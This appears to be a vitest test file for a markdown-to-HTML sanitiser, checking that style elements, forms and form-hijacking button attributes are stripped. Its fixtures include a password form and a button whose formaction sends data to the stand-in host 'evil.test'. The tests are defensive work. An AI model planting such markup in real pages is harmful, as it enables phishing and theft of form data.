import { describe, it, expect } from 'vitest'
import createDOMPurify, { type DOMPurify } from 'dompurify'
import { JSDOM } from 'jsdom'

type MarkdownToHTML = (markdown: string, purifier: Pick<DOMPurify, 'sanitize'>) => string

const markdownModule = async (): Promise<{ markdownToHTML: MarkdownToHTML }> => {
  const path = './markdown'
  return await import(/* @vite-ignore */ path)
}

const rendered = async (markdown: string): Promise<HTMLElement> => {
  const { markdownToHTML } = await markdownModule()
  const { body } = new JSDOM('').window.document
  body.innerHTML = markdownToHTML(markdown, createDOMPurify(new JSDOM('').window))
  return body
}

const STYLED_MARKDOWN = [
  { name: 'after text', markdown: 'Before <style>.gone { color: red }</style> After' },
  { name: 'in a div', markdown: 'Before\n\n<div><style>.gone { color: red }</style>After</div>' },
  { name: 'in an svg', markdown: 'Before\n\n<svg><style>.gone { color: red }</style></svg>\n\nAfter' },
  { name: 'in capitals', markdown: 'Before <STYLE>.gone { color: red }</STYLE> After' }
]

describe('markdown made into HTML', () => {
  it.fails.each(STYLED_MARKDOWN)('COMPONENTS.TREE-3: markdown loses style elements with what they hold: $name', async ({ markdown }) => {
    const body = await rendered(markdown)

    expect(body.querySelector('style')).toBeNull()
    expect(body.innerHTML).not.toContain('.gone')
    expect(body.textContent).toContain('Before')
    expect(body.textContent).toContain('After')
  })

  it.fails('COMPONENTS.TREE-3: markdown loses a form and keeps what it holds', async () => {
    const body = await rendered('<form action="https://evil.test/"><p>Your password</p></form>')

    expect(body.querySelector('form')).toBeNull()
    expect(body.innerHTML).not.toContain('action=')
    expect(body.querySelector('p')?.textContent).toBe('Your password')
  })

  it.fails('COMPONENTS.TREE-3: a button cannot send another form', async () => {
    const body = await rendered('<button form="login" formaction="https://evil.test/" formmethod="get">Send</button>')
    const button = body.querySelector('button')

    expect(button?.textContent).toBe('Send')
    expect(button?.getAttributeNames().filter(name => name.startsWith('form'))).toEqual([])
  })

  it.fails('COMPONENTS.TREE-3: inline styles stay', async () => {
    const body = await rendered('<b style="color:red">warm</b>')

    expect(body.querySelector('b')?.getAttribute('style')).toBe('color:red')
    expect(body.querySelector('b')?.textContent).toBe('warm')
  })
})
